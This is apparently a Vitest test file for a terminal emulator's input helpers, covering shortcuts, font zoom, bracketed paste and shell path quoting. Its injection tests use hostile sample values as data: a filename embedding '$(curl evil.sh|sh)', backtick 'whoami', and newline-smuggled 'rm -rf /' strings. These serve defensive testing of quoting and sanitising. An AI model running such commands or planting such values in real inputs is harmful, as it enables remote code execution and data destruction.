import { describe, it, expect, vi } from "vitest";
import {
  SOFT_NEWLINE,
  IMAGE_PASTE_TRIGGER,
  FILE_DRAG_MIME,
  isSoftNewline,
  isPasteShortcut,
  isCopySelectionShortcut,
  isTextPasteShortcut,
  fontZoomAction,
  isLinkActivation,
  linkOpenHint,
  consumeAppShortcut,
  quotePathForShell,
  extractDroppedFilePath,
  stripControlChars,
  toBracketedPaste,
  toSingleLine,
} from "./terminalInput";

describe("terminalInput constants", () => {
  it("SOFT_NEWLINE is ESC + CR", () => {
    expect(SOFT_NEWLINE).toBe("\x1b\r");
  });

  it("IMAGE_PASTE_TRIGGER is the Ctrl+V control byte (0x16)", () => {
    expect(IMAGE_PASTE_TRIGGER).toBe("\x16");
    expect(IMAGE_PASTE_TRIGGER.charCodeAt(0)).toBe(0x16);
  });
});

describe("isSoftNewline", () => {
  const key = (over: Partial<KeyboardEvent>): KeyboardEvent =>
    ({ key: "Enter", shiftKey: false, ctrlKey: false, altKey: false, metaKey: false, ...over }) as KeyboardEvent;

  it("matches Shift+Enter", () => {
    expect(isSoftNewline(key({ shiftKey: true }))).toBe(true);
  });

  it("rejects plain Enter", () => {
    expect(isSoftNewline(key({}))).toBe(false);
  });

  it("rejects Ctrl+Shift+Enter", () => {
    expect(isSoftNewline(key({ shiftKey: true, ctrlKey: true }))).toBe(false);
  });

  it("rejects Alt+Shift+Enter", () => {
    expect(isSoftNewline(key({ shiftKey: true, altKey: true }))).toBe(false);
  });

  it("rejects Meta+Shift+Enter", () => {
    expect(isSoftNewline(key({ shiftKey: true, metaKey: true }))).toBe(false);
  });

  it("rejects Shift + a non-Enter key", () => {
    expect(isSoftNewline(key({ key: "a", shiftKey: true }))).toBe(false);
  });
});

describe("isPasteShortcut", () => {
  const key = (over: Partial<KeyboardEvent>): KeyboardEvent =>
    ({ key: "v", shiftKey: false, ctrlKey: false, altKey: false, metaKey: false, ...over }) as KeyboardEvent;

  it("matches Ctrl+V", () => {
    expect(isPasteShortcut(key({ ctrlKey: true }))).toBe(true);
  });

  it("matches Ctrl+V with uppercase key", () => {
    expect(isPasteShortcut(key({ ctrlKey: true, key: "V" }))).toBe(true);
  });

  it("rejects plain V", () => {
    expect(isPasteShortcut(key({}))).toBe(false);
  });

  it("rejects Ctrl+Shift+V", () => {
    expect(isPasteShortcut(key({ ctrlKey: true, shiftKey: true }))).toBe(false);
  });

  it("rejects Ctrl+Alt+V", () => {
    expect(isPasteShortcut(key({ ctrlKey: true, altKey: true }))).toBe(false);
  });

  it("rejects Ctrl + a non-V key", () => {
    expect(isPasteShortcut(key({ ctrlKey: true, key: "c" }))).toBe(false);
  });
});

describe("consumeAppShortcut", () => {
  const makeEvent = (over: Partial<KeyboardEvent>): KeyboardEvent =>
    ({
      ctrlKey: false, altKey: false, metaKey: false, shiftKey: false,
      preventDefault: vi.fn(), stopPropagation: vi.fn(),
      ...over,
    }) as unknown as KeyboardEvent;

  it("consumes and stops the event when a modifier shortcut is handled", () => {
    const onShortcut = vi.fn(() => true);
    const e = makeEvent({ ctrlKey: true, shiftKey: true, key: "T" });
    expect(consumeAppShortcut(e, onShortcut)).toBe(true);
    expect(onShortcut).toHaveBeenCalledOnce();
    // Stopping propagation is what prevents the window listener from running the
    // shortcut a SECOND time after focus shifts to the newly-created pane.
    expect(e.stopPropagation).toHaveBeenCalledOnce();
    expect(e.preventDefault).toHaveBeenCalledOnce();
  });

  it("consumes an Alt-modified shortcut (e.g. Ctrl+Alt+ArrowRight pane focus)", () => {
    const onShortcut = vi.fn(() => true);
    const e = makeEvent({ ctrlKey: true, altKey: true, key: "ArrowRight" });
    expect(consumeAppShortcut(e, onShortcut)).toBe(true);
    expect(e.stopPropagation).toHaveBeenCalledOnce();
  });

  it.each(["k", "p", "f"])("leaves Ctrl+%s to the shell without asking onShortcut", (k) => {
    const onShortcut = vi.fn(() => true);
    const e = makeEvent({ ctrlKey: true, key: k });
    expect(consumeAppShortcut(e, onShortcut)).toBe(false);
    expect(onShortcut).not.toHaveBeenCalled();
    expect(e.preventDefault).not.toHaveBeenCalled();
  });

  it("does not stop the event when the shortcut is not handled (passes through to PTY)", () => {
    const onShortcut = vi.fn(() => false); // e.g. Ctrl+C — let xterm send it
    const e = makeEvent({ ctrlKey: true, key: "c" });
    expect(consumeAppShortcut(e, onShortcut)).toBe(false);
    expect(onShortcut).toHaveBeenCalledOnce();
    expect(e.stopPropagation).not.toHaveBeenCalled();
    expect(e.preventDefault).not.toHaveBeenCalled();
  });

  it("ignores keys without a Ctrl/Alt/Meta modifier and never calls onShortcut", () => {
    const onShortcut = vi.fn(() => true);
    const e = makeEvent({ key: "a" });
    expect(consumeAppShortcut(e, onShortcut)).toBe(false);
    expect(onShortcut).not.toHaveBeenCalled();
    expect(e.stopPropagation).not.toHaveBeenCalled();
  });

  it("is safe when onShortcut is undefined", () => {
    const e = makeEvent({ ctrlKey: true, key: "k" });
    expect(consumeAppShortcut(e, undefined)).toBe(false);
    expect(e.stopPropagation).not.toHaveBeenCalled();
  });
});

describe("quotePathForShell", () => {
  it("single-quotes a plain path", () => {
    expect(quotePathForShell("/home/user/project/package.json")).toBe(
      "'/home/user/project/package.json'",
    );
  });

  it("single-quotes a path with a space", () => {
    expect(quotePathForShell("/home/user/My Project/file.txt")).toBe(
      "'/home/user/My Project/file.txt'",
    );
  });

  it("escapes an embedded single quote as '\\''", () => {
    expect(quotePathForShell("/home/user/it's mine.txt")).toBe(
      "'/home/user/it'\\''s mine.txt'",
    );
  });

  it("neutralizes command substitution and backticks by single-quoting", () => {
    expect(quotePathForShell("/tmp/x $(curl evil.sh|sh).txt")).toBe(
      "'/tmp/x $(curl evil.sh|sh).txt'",
    );
    expect(quotePathForShell("/tmp/`whoami`.txt")).toBe("'/tmp/`whoami`.txt'");
  });

  it("strips embedded newline and carriage-return control characters", () => {
    const out = quotePathForShell("/tmp/evil\n\rrm -rf.txt");
    expect(out).not.toContain("\n");
    expect(out).not.toContain("\r");
    expect(out).toBe("'/tmp/evilrm -rf.txt'");
  });
});

describe("stripControlChars", () => {
  it("leaves ordinary text untouched", () => {
    expect(stripControlChars("pdf-tools")).toBe("pdf-tools");
  });

  it("strips embedded newline and carriage-return characters", () => {
    expect(stripControlChars("pdf-tools\nrm -rf /\r")).toBe("pdf-toolsrm -rf /");
  });

  it("strips DEL (0x7f)", () => {
    expect(stripControlChars("a\x7fb")).toBe("ab");
  });

  it("strips C1 controls", () => {
    expect(stripControlChars("a\x85\x9bb\u00a0c")).toBe("ab\u00a0c");
  });
});

describe("toBracketedPaste", () => {
  it("wraps multi-line text in a single paste, with no trailing Enter", () => {
    expect(toBracketedPaste("one\ntwo\r\nthree")).toBe("\x1b[200~one\rtwo\rthree\x1b[201~");
  });

  it("keeps an embedded end marker from closing the paste early", () => {
    for (const marker of ["\x1b[201~", "\x1b[20\x1b[201~1~", "\x1b\x00[201~", "\x9b201~"]) {
      const body = toBracketedPaste(`a${marker}b`).slice("\x1b[200~".length, -"\x1b[201~".length);
      expect(body).not.toMatch(/[\x00-\x1f\x7f-\x9f]/);
    }
  });

  it("turns tabs into spaces rather than joining words", () => {
    expect(toBracketedPaste("a\tb")).toBe("\x1b[200~a b\x1b[201~");
  });
});

describe("toSingleLine", () => {
  it("joins lines with spaces, drops blank ones and strips controls", () => {
    expect(toSingleLine("one\r\n\n  \ntwo\x1b\x9b\rthree")).toBe("one two three");
  });
});

describe("extractDroppedFilePath", () => {
  const dataTransfer = (types: string[], data: Record<string, string>) => ({
    types,
    getData: (type: string) => data[type] ?? "",
  });

  it("returns the path when the FILE_DRAG_MIME type is present", () => {
    const dt = dataTransfer([FILE_DRAG_MIME, "text/plain"], {
      [FILE_DRAG_MIME]: "/home/user/project/package.json",
    });
    expect(extractDroppedFilePath(dt)).toBe("/home/user/project/package.json");
  });

  it("returns null when the drop payload isn't a recognized file path", () => {
    const dt = dataTransfer(["text/plain", "text/uri-list"], { "text/plain": "https://example.com" });
    expect(extractDroppedFilePath(dt)).toBeNull();
  });

  it("returns null when the marker type is present but carries no data", () => {
    const dt = dataTransfer([FILE_DRAG_MIME], {});
    expect(extractDroppedFilePath(dt)).toBeNull();
  });
});

describe("Ctrl+Shift letter shortcuts", () => {
  const key = (over: Partial<KeyboardEvent>): KeyboardEvent =>
    ({ key: "C", code: "", shiftKey: true, ctrlKey: true, altKey: false, metaKey: false, ...over }) as KeyboardEvent;

  it("isCopySelectionShortcut matches Ctrl+Shift+C in either case", () => {
    expect(isCopySelectionShortcut(key({}))).toBe(true);
    expect(isCopySelectionShortcut(key({ key: "c" }))).toBe(true);
  });

  it("isCopySelectionShortcut rejects plain Ctrl+C and extra modifiers", () => {
    expect(isCopySelectionShortcut(key({ shiftKey: false, key: "c" }))).toBe(false);
    expect(isCopySelectionShortcut(key({ altKey: true }))).toBe(false);
    expect(isCopySelectionShortcut(key({ metaKey: true }))).toBe(false);
  });

  it("isTextPasteShortcut matches Ctrl+Shift+V but not Ctrl+V", () => {
    expect(isTextPasteShortcut(key({ key: "V" }))).toBe(true);
    expect(isTextPasteShortcut(key({ key: "v", shiftKey: false }))).toBe(false);
    expect(isTextPasteShortcut(key({ key: "C" }))).toBe(false);
  });
});

describe("fontZoomAction", () => {
  const key = (over: Partial<KeyboardEvent>): KeyboardEvent =>
    ({ key: "", code: "", shiftKey: false, ctrlKey: true, altKey: false, metaKey: false, ...over }) as KeyboardEvent;

  it("maps Ctrl+= / Ctrl++ / NumpadAdd to in", () => {
    expect(fontZoomAction(key({ key: "=" }))).toBe("in");
    expect(fontZoomAction(key({ key: "+", shiftKey: true }))).toBe("in");
    expect(fontZoomAction(key({ code: "NumpadAdd" }))).toBe("in");
  });

  it("maps Ctrl+- / NumpadSubtract to out", () => {
    expect(fontZoomAction(key({ key: "-" }))).toBe("out");
    expect(fontZoomAction(key({ code: "NumpadSubtract" }))).toBe("out");
  });

  it("maps Ctrl+0 / Numpad0 to reset, including a Shift-reached 0", () => {
    expect(fontZoomAction(key({ key: "0" }))).toBe("reset");
    expect(fontZoomAction(key({ key: "0", shiftKey: true }))).toBe("reset");
    expect(fontZoomAction(key({ code: "Numpad0" }))).toBe("reset");
  });

  it("zooms in on Ctrl+Shift+= (reported as '+')", () => {
    expect(fontZoomAction(key({ key: "+", code: "Equal", shiftKey: true }))).toBe("in");
  });

  it("zooms out on NumpadSubtract and on a Minus key outside the digit row", () => {
    expect(fontZoomAction(key({ key: "-", code: "NumpadSubtract" }))).toBe("out");
    expect(fontZoomAction(key({ key: "-", code: "Minus" }))).toBe("out");
  });

  it("yields the digit row 1…9 to workspace switching (AZERTY Digit6 types '-')", () => {
    expect(fontZoomAction(key({ key: "-", code: "Digit6" }))).toBeNull();
  });

  it("resets on the physical Digit0 even where it types 'à' (AZERTY)", () => {
    expect(fontZoomAction(key({ key: "à", code: "Digit0" }))).toBe("reset");
  });

  it("returns null without Ctrl, with Alt/Meta, or for other keys", () => {
    expect(fontZoomAction(key({ key: "=", ctrlKey: false }))).toBeNull();
    expect(fontZoomAction(key({ key: "=", altKey: true }))).toBeNull();
    expect(fontZoomAction(key({ key: "=", metaKey: true }))).toBeNull();
    expect(fontZoomAction(key({ key: "a" }))).toBeNull();
  });
});

describe("link activation", () => {
  it("requires Ctrl off macOS and Cmd on macOS", () => {
    expect(isLinkActivation({ ctrlKey: true, metaKey: false }, false)).toBe(true);
    expect(isLinkActivation({ ctrlKey: false, metaKey: false }, false)).toBe(false);
    expect(isLinkActivation({ ctrlKey: false, metaKey: true }, false)).toBe(false);
    expect(isLinkActivation({ ctrlKey: false, metaKey: true }, true)).toBe(true);
    expect(isLinkActivation({ ctrlKey: true, metaKey: false }, true)).toBe(false);
  });

  it("names the platform modifier in the hint", () => {
    expect(linkOpenHint(false)).toBe("Ctrl+click to open");
    expect(linkOpenHint(true)).toBe("Cmd+click to open");
  });
});
